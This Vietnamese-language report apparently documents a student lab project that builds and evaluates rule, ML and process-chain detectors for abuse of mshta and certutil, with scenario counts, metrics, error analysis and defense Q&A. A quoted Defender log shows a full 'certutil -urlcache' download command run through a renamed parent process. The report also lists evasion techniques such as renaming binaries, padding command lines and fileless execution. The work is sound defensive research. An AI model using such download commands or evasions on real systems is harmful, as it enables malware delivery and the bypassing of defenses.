# Kết quả chi tiết — D05 LOLBins Abuse Detection

Tài liệu này tổng hợp số liệu thô từ các lần chạy thực tế, dùng làm nguyên liệu cho mục B (biến thể/evasion) và mục D (đánh giá/phân tích lỗi) của báo cáo.

## 1. Bảng 13 scenario và số lượng mẫu thu được

| ID | Nhóm | Mô tả | Số mẫu |
|---|---|---|---|
| B01 | benign | `certutil -hashfile` | 60 |
| B02 | benign | `certutil -store My` | 60 |
| B03 | benign | `certutil -encode` (ghi vào `D05_Lab\out`) | 60 |
| B04 | benign | `mshta` mở `.hta` trong `Program Files` | 60 |
| B05 | benign | như B04, gọi qua `cmd.exe` | 60 |
| BG | benign (nền) | thao tác tay, không chạy script | 4 |
| P01 | PoC | `mshta` mở `.hta` cục bộ (ghi marker) | 60 |
| P02 | PoC | `mshta` tải `.hta` từ URL | 60 |
| P03 | PoC | `certutil -urlcache` tải file | 20 |
| P04 | PoC | `certutil -decode` ghi vào `Users\Public` | 60 |
| V01 | biến thể | `mshta` case/spacing bất thường | 60 |
| V02 | biến thể | `certutil` đổi tên thành `cu.exe` | 20 |
| V03 | biến thể | `cmd.exe` đổi tên thành `winword.exe` gọi `certutil` | 20 |
| V04 | biến thể | chuỗi `cmd → powershell → mshta` kèm URL | 60 |
| **Tổng** | | | **664** |

Ghi chú: P03/V02/V03 chỉ có 20 mẫu (so với 60 của các scenario khác) vì ban đầu bị Windows Defender chặn hoàn toàn ở batch1-3, phải tắt Defender và chạy bổ sung riêng ở batch4 (xem mục 3).

## 2. Mục B — Trade-off biến thể

| Biến thể | Thay đổi so với PoC gốc | Quan sát được trong telemetry | Bị phát hiện bởi |
|---|---|---|---|
| V01 | Đổi case (`MsHtA.eXe`) | `CommandLine` case bất thường; vị trí file vẫn ngoài `Program Files` | Lớp 1 (path check), Lớp 2 |
| V02 | Đổi tên binary (`certutil.exe` → `cu.exe`) | `Image` đổi nhưng `OriginalFileName` (PE metadata) vẫn là `CertUtil.exe` | Lớp 1, Lớp 2 (feature `is_renamed`) |
| V03 | Đổi tên parent (`cmd.exe` → `winword.exe`) | `ParentImage` là `winword.exe` nhưng tiến trình con `certutil.exe` vẫn giữ nguyên `OriginalFileName` | Lớp 1 (parent bất thường), Lớp 3 |
| V04 | Chuỗi 2 tầng (`cmd → powershell → mshta`) kèm URL | Cần xem cả tổ tiên 2 cấp (grandparent), không chỉ parent trực tiếp | Lớp 1 (parent=powershell+URL), Lớp 3 (grandparent+URL) |

**Nhận xét trade-off:** càng thay đổi nhiều ở lớp cú pháp (tên file, case, parent) thì càng khó bị rule đơn giản dựa trên "tên file" bắt được, nhưng **PE metadata (`OriginalFileName`) không đổi theo tên file**, nên vẫn là tín hiệu đáng tin cậy xuyên suốt mọi biến thể đổi tên. Biến thể chuỗi nhiều tầng (V04) đòi hỏi lớp phát hiện phải "nhìn xa" hơn 1 cấp cha — đây chính là giá trị của Lớp 3 so với Lớp 1 (vốn chỉ đọc parent trực tiếp có sẵn trong cùng 1 event).

## 3. Phát hiện quan trọng: Windows Defender tự chặn P03/V02/V03

Cả 3 scenario dùng `certutil -urlcache` đều bị Windows Defender phát hiện và xử lý **trước khi Sysmon kịp ghi ProcessCreate**:

```
Name: Trojan:Win32/Ceprolad.A
Path: CmdLine:_C:\Users\Public\winword.exe /c certutil.exe -urlcache -split -f http://192.168.153.1:8000/marker.txt C:\Users\Public\m.txt
Action: Remove
```

Xác nhận bằng cách grep log Sysmon: lệnh `urlcache` thật hoàn toàn không xuất hiện trong `sysmon_batch1-3.jsonl` (chỉ có lệnh dọn dẹp `certutil -urlcache * delete` ở cuối script), chứng tỏ tiến trình bị diệt trước khi tạo xong.

**Ý nghĩa cho báo cáo:** đây là bằng chứng cho thấy công cụ bảo vệ sẵn có (AV signature-based) đã chặn được biến thể "ngây thơ" của kỹ thuật T1105 (ingress tool transfer qua certutil), nhưng đồng thời khiến việc thu dữ liệu PoC khó khăn hơn — phải tắt Defender (`DisableRealtimeMonitoring`, `DisableBehaviorMonitoring`) trong môi trường lab cô lập để lấy đủ dữ liệu. Đây cũng là lý do chính đáng để phát triển detector tuỳ chỉnh: phát hiện dựa trên hành vi/chuỗi sẽ không bị "mù" trước các biến thể né tránh signature AV truyền thống.

## 4. Mục D — Quá trình sửa lỗi detector (error analysis)

### 4.1. Lớp 1 (Rule-based)

| | TP | FP | FN | TN | Precision | Recall | F1 | FPR |
|---|---|---|---|---|---|---|---|---|
| v1 (ban đầu) | 360 | 60 | 0 | 244 | 0.857 | 1.000 | 0.923 | 0.197 |
| v2 (đã sửa) | 360 | 0 | 0 | 304 | 1.000 | 1.000 | 1.000 | 0.000 |

**Nguyên nhân FP ở v1:** toàn bộ 60/60 mẫu B05 (benign, `mshta` mở file hợp lệ trong `Program Files`) bị flag nhầm vì luật "khoảng trắng kép sau tên lệnh" quá nhạy — `CommandLine` thật của B05 có 2 khoảng trắng (`mshta.exe  "C:\Program Files\..."`) do cách PowerShell dựng câu lệnh lồng nhau trong `runner.ps1`, hoàn toàn không liên quan đến hành vi tấn công.

**Cách sửa:** bỏ hẳn tiêu chí "số khoảng trắng", giữ lại 2 tiêu chí khác (case bất thường trong tên lệnh + vị trí file không nằm trong `Program Files`) — vẫn bắt đúng V01 (biến thể case lạ) mà không đánh đổi.

### 4.2. Lớp 3 (Chain/Graph correlation)

| | TP | FP | FN | TN | Precision | Recall | F1 | FPR |
|---|---|---|---|---|---|---|---|---|
| v1 (ban đầu) | 360 | 240 | 0 | 64 | 0.600 | 1.000 | 0.750 | 0.789 |
| v2 (đã sửa) | 360 | 0 | 0 | 304 | 1.000 | 1.000 | 1.000 | 0.000 |

**Nguyên nhân FP ở v1:** toàn bộ B01, B02, B03, B05 (240 mẫu) bị flag nhầm vì 3 tín hiệu hành vi vô tình bắt trúng chính hạ tầng kiểm thử, không phải hành vi PoC:

1. **Marker file-write quá rộng** (`d05_lab`) khớp luôn `C:\D05_Lab\logs\ground_truth.csv` — file mà `runner.ps1` tự ghi log sau **mọi** scenario (kể cả B01/B02 vốn không ghi file nào), và khớp cả `C:\D05_Lab\out\` — nơi B03 ghi output benign hợp lệ.
2. **Tín hiệu "chuỗi 2 tầng bất thường"** kích hoạt cho mọi scenario vì toàn bộ 13 kịch bản đều được gọi từ cùng một phiên PowerShell (`runner.ps1`), nên ai cũng có tổ tiên dạng `cmd.exe ↔ powershell.exe` — đây là hệ quả của cách chạy test harness, không phải dấu hiệu tấn công.
3. **Tín hiệu "sinh tiến trình con"** nhiều khả năng bắt trúng `conhost.exe` — tiến trình Windows tự sinh ra cho console app chạy ở chế độ ẩn (`-WindowStyle Hidden`), vô hại.

**Cách sửa:**
1. Loại trừ rõ `ground_truth.csv`, `\logs\`, `\out\` khỏi marker ghi file; giữ lại `\markers\` (nơi PoC thật sự ghi dấu vết) để không mất khả năng bắt P01.
2. Yêu cầu tín hiệu "chuỗi 2 tầng" phải đi kèm có URL/`urlcache` trong chính `CommandLine`, thay vì đứng độc lập.
3. Loại `conhost.exe` khỏi việc tính "sinh tiến trình con".

**Bài học rút ra (đưa vào phần giới hạn của báo cáo):** một detector dựa trên hành vi (process tree, file write, network) rất dễ bị nhiễu bởi chính hạ tầng đo lường nếu không tách bạch rõ "hành vi của mẫu thử" và "hành vi của công cụ đo". Đây là rủi ro thực tế khi triển khai EDR trong môi trường có nhiều tiến trình nền/script quản trị chạy thường xuyên — nhấn mạnh tầm quan trọng của việc kiểm thử detector trên dữ liệu benign đa dạng (not chỉ dữ liệu PoC) trước khi triển khai.

### 4.3. Lớp 2 (ML)
Không phát hiện lỗi thiết kế nào cần sửa. Đạt `Precision=Recall=F1=1.000` ngay từ lần train đầu tiên, trên tập scenario hoàn toàn chưa thấy lúc train (`B01, BG, P01, V02`) — cho thấy các đặc trưng được thiết kế (`cmdline_has_url`, `cmdline_length`, `parent_cmdline_length`, `cmdline_target_in_userwritable`...) tổng quát hoá tốt.

## 5. Kết quả cuối cùng (sau khi sửa toàn bộ)

| Lớp | Phạm vi đánh giá | Precision | Recall | F1 | FPR |
|---|---|---|---|---|---|
| Lớp 1 — Rule | toàn bộ 664 dòng | 1.000 | 1.000 | 1.000 | 0.000 |
| Lớp 2 — ML | 144 dòng (held-out) | 1.000 | 1.000 | 1.000 | 0.000 |
| Lớp 3 — Chain | toàn bộ 664 dòng | 1.000 | 1.000 | 1.000 | 0.000 |
| Ensemble (OR / đa số) | 144 dòng (tập công bằng) | 1.000 | 1.000 | 1.000 | 0.000 |

## 6. Giới hạn cần nêu trong báo cáo (không nên che giấu)
- Dữ liệu chỉ gồm 13 kịch bản được thiết kế trước trong môi trường lab kiểm soát — kết quả hoàn hảo phản ánh khả năng phân biệt tốt trên **các kỹ thuật đã biết**, không đảm bảo chống được biến thể né tránh tinh vi hơn chưa được thử nghiệm.
- Một số điều kiện loại trừ ở Lớp 3 (`ground_truth.csv`, `\logs\`, `\out\`) mang tính đặc thù của lab này; nếu triển khai thực tế cần thay bằng cơ chế tổng quát hơn (ví dụ: whitelist theo chữ ký số của tiến trình ghi, không whitelist theo đường dẫn cứng).
- P03/V02/V03 chỉ có 20 mẫu (so với 60 của các scenario khác) do giới hạn thời gian sau khi phải tắt Defender và chạy bổ sung — nếu muốn kết luận thống kê chắc chắn hơn nên tăng số mẫu các scenario này lên tương đương.

## 7. Phân tích Ablation, SHAP & Gợi ý trả lời vấn đáp

Phần này tổng hợp kết quả từ `scripts/ablation.py` (`ablation_result.txt`) và `scripts/shap_explain.py` (`shap_values_test.csv`) để giải thích rõ **vì sao cả 3 lớp đều đạt F1 = 1.000 trên tập lab** và chủ động trả lời các câu hỏi phản biện thường gặp khi bảo vệ đồ án.

### 7.1. Phát hiện quan trọng từ Ablation Study & SHAP
- **Lớp 1 (Rule-based):** Các luật có tính dự phòng cao; hai tín hiệu gánh nhiều mẫu nhất là kiểm tra vị trí file `.hta` ngoài `Program Files` (chỉ riêng tín hiệu này bắt `240/360`, bỏ đi tụt Recall còn `0.833`) và `-decode` vào thư mục user-writable (bỏ đi tụt Recall còn `0.833`).
- **Lớp 2 (ML — RandomForest, test held-out `B01, BG, P01, V02`):**
  - Khi bỏ nhóm đặc trưng **độ dài lệnh** (`cmdline_length`, `parent_cmdline_length`), Recall tụt mạnh từ `1.000` xuống **`0.250`** (FN = 60, toàn bộ là kịch bản `P01`, F1 = `0.400`).
  - Giá trị SHAP trung bình trên `P01` xác nhận `parent_cmdline_length` (`+0.205`) và `cmdline_length` (`+0.114`) đóng góp lớn nhất, trong khi `is_renamed`, `path_is_system32`, `path_is_userwritable` có SHAP = `0.000`.
  - **Kết luận thẳng thắn:** Mô hình đang học một phần "đường tắt" (*shortcut learning*) từ cấu trúc độ dài lệnh cố định của `runner.ps1` thay vì chỉ học ngữ nghĩa hành vi.
- **Lớp 3 (Chain/Graph):**
  - Chỉ riêng tín hiệu **ghi file vào thư mục user-writable (EID 11)** đã bắt **`359/360` mẫu (`99.7%`)**; nếu bỏ tín hiệu này, Recall giảm còn **`0.325`** (lọt 243 mẫu).
  - Tín hiệu **sinh tiến trình con** đạt **`0/360`** vì file `.hta` mô phỏng an toàn trong lab chỉ ghi file text marker, không spawn shell thật (`cmd`/`powershell`).

### 7.2. Bộ câu hỏi vấn đáp thường gặp & Cách trả lời chắc chắn

1. **Hỏi: *Sao bảng kết quả toàn 1.000 hết vậy? Có bị data leakage hay overfit không?***
   - **Trả lời:** Không có data leakage vì Lớp 2 đã chia train/test theo **`scenario_id` (group split)** chứ không chia ngẫu nhiên theo dòng — 4 kịch bản test (`B01, BG, P01, V02`) hoàn toàn chưa xuất hiện lúc train. Tuy nhiên, nhóm thừa nhận `1.000` đạt được là do **dữ liệu lab có kiểm soát (13 kịch bản lặp lại với độ biến thiên thấp)**. Kết quả Ablation/SHAP cũng đã chỉ ra điểm yếu thực tế (ML phụ thuộc vào độ dài lệnh trên `P01`, Lớp 3 phụ thuộc mạnh vào `FileCreate`), chứng tỏ nhóm hiểu rõ giới hạn của mô hình chứ không thần thánh hoá con số `1.000`.

2. **Hỏi: *Nếu cả 3 lớp đều đạt F1 = 1.000 thì cần gì phải kết hợp 3 lớp (Ensemble)?***
   - **Trả lời:** Trên 13 kịch bản hiện tại, 3 lớp cho cùng kết quả sau khi tinh chỉnh v2, nhưng **bề mặt né tránh (evasion surface) của từng lớp khác nhau hoàn toàn**:
     - Lớp 1 dễ bị lách bởi biến thể cú pháp chưa viết rule (vd `certutil -verifyctl`, cờ dùng dấu `/` thay `-`, hoặc chèn chuỗi giả chứa `program files`), nhưng Lớp 2 và Lớp 3 vẫn có cơ hội bắt theo hành vi.
     - Lớp 2 dễ bị lách bằng *adversarial padding* (đệm khoảng trắng/tham số để đổi `cmdline_length`), nhưng Lớp 1 (dựa trên cờ/metadata) và Lớp 3 (dựa trên EID 3/11) không bị ảnh hưởng.
     - Lớp 3 dễ bị lách bởi tấn công *fileless/in-memory* (không tạo EID 11) hoặc *sleep evasion* (`> 30s`), nhưng Lớp 1 & Lớp 2 vẫn phát hiện ngay tại thời điểm `ProcessCreate` (EID 1).
     - Kết hợp **Ensemble đa số (≥ 2/3)** giúp cân bằng giữa chống né tránh và giảm false positive trong môi trường thực tế.

3. **Hỏi: *Tại sao Lớp 1 và Lớp 3 ban đầu bị nhiều FP (60 và 240 mẫu), cách sửa có phải là "hardcode theo lab" không?***
   - **Trả lời:** Với Lớp 1, lỗi 60 FP ở `B05` là do rule đếm khoảng trắng kép quá nhạy với cách PowerShell dựng chuỗi — bỏ tiêu chí này là cải tiến đúng bản chất, không phải hardcode. Với Lớp 3, việc loại trừ `conhost.exe` và yêu cầu chuỗi 2 tầng đi kèm URL là cải tiến tổng quát; riêng việc loại trừ đường dẫn `ground_truth.csv`, `\logs\`, `\out\` là đặc thù của test harness lab này (nhóm đã ghi rõ trong mục 6 rằng khi triển khai thực tế phải thay bằng whitelist theo chữ ký số/ACL thay vì đường dẫn cứng).

4. **Hỏi: *Nếu kẻ tấn công đổi tên file hoặc đổi tên tiến trình cha thì hệ thống có mù không?***
   - **Trả lời:** Với đổi tên binary (`V02`: `certutil.exe → cu.exe`), hệ thống không bị mù vì lọc theo **PE metadata `OriginalFileName`** của Sysmon (không đổi khi đổi tên file). Với đổi tên parent (`V03`: `cmd.exe → winword.exe`), Lớp 1 bắt qua whitelist parent chuẩn và Lớp 3 bắt qua hành vi mạng/ghi file. Giới hạn còn lại là nếu kẻ tấn công sửa luôn PE Resource (`OriginalFileName`) hoặc dùng LOLBin khác ngoài `mshta`/`certutil` (như `rundll32`, `regsvr32`, `bitsadmin`) thì cần mở rộng bộ lọc đầu vào.
